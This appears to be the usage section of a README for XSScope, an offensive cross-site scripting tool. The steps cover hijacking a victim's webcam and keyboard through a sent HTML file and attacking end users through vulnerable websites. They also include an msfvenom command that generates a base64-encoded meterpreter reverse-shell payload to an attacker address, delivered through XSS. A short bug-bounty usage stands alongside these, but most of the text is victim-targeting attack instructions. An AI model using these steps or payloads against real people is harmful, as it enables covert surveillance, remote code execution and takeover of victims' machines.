## Usage 1 - Hijack other's webcam and keyboard
- Run xsscope.py by executing:  
```python3 xsscope.py```
- Send the generated ```.html``` file to the victim and wait for him/her to open the HTML file.  
- The logs are stored into Xsscope Folder.

## Usage 2 - Hunting for XSS in Bug Bounty
- Run xsscope.py by executing:  
```python3 xsscope.py```
- Go to "XSS Build"
- Copy the payloads and use them in websites and hopefully get a XSS.
- (Optional) If you want to save all payloads as an intruder file, click Main -> Save as intruder

## Usage 3 - Attack end-users from a vulnerable Website
- Run xsscope.py by executing:  
```python3 xsscope.py```
- Go to "Add HTML code"
- Choose a pregenerated HTML codes from software, or add your own HTML code.
- Click "Apply Code" when you finish.
- Go to XSS Payloads (inside "Add HTML code" window)
- Try 1 of our 10 payloads, or make your own, and paste it on the website.

## Usage 4 - Execute Remote Javascript Code into the victim's browser  
- Run xsscope.py by executing:  
```python3 xsscope.py```
- Go to Reverse Shell
- On the terminal, copy the generated Payload and use it as a XSS payload
- If payload successfully triggers, a new session will open.
### Command examples:
```alert(1)```  
```prompt('js code execution by xsscope')```  
```open('https://website.com')```  
```document.querySelector('.title').textContent = 'Injected by XSScope'```  //This changes the title of the website  
```document.getElementsByTagName("img")[0].src = "https://website.com/image.png";```  //This changes an image in the website  
- and so on... you can use any javascript code you want to be executed  

### Usage 5 - Execute .NET Shellcode commands
**Note:** When entering your command/payload, make sure they are base64-encoded.  
**Purpose:** Getting an reverse shell by using Msfvenom payloads from a targeted user via XSS  
Steps:  
1. Open a new terminal and generate a base64-encoded Reverse_tcp with Msfvenom  
```msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.128.73 LPORT=4444 -f raw | base64```  
![generating_base64_encoded_payload](https://i.imgur.com/C0UaGDV.png)
2. The output (please refer to the photo) is our command which we will enter on XSScope
3. Now open XSScope by executing on your terminal ```python3 xsscope.py```  
4. Go to *Agent Module*  
5. Check on *Execute .NET Shellcode commands*  
![preparing_js_payload](https://i.imgur.com/iW84ow7.png)  
6. Click *Build Payload*  
7. Click on *Main* and paste the payload we got on the first step
8. Paste the payload into a Vulnerable Site and XSS payload is going to be triggered  

**Note:** This is just a demo of the feature usage. You can use another C2 Framework and you can use different type of payload, as long as they are base64-encoded.